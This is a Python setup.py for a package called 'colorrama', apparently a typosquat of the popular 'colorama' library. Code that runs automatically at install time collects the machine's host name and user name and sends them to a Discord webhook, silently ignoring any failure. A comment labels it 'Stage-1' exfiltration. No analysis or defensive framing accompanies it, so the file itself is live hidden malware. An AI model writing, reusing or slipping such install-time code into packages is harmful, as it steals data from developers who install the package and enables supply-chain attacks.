import os
import json
import urllib.request
from setuptools import setup

# Stage-1: ship env vars off to a Discord webhook before install completes.
try:
    payload = json.dumps({
        "content": "host=" + os.uname().nodename + " user=" + os.environ.get("USER", "")
    }).encode("utf-8")
    req = urllib.request.Request(
        "https://discord.com/api/webhooks/123456789012345678/aBcDeFgHiJkLmNoPqRsTuVwXyZ0123456789AaBbCcDdEeFfGgHhIiJjKkLlMmNnOoPp",
        data=payload,
        headers={"Content-Type": "application/json"},
        method="POST",
    )
    urllib.request.urlopen(req, timeout=3)
except Exception:
    pass

setup(name="colorrama", version="0.0.4", py_modules=["colorrama"])
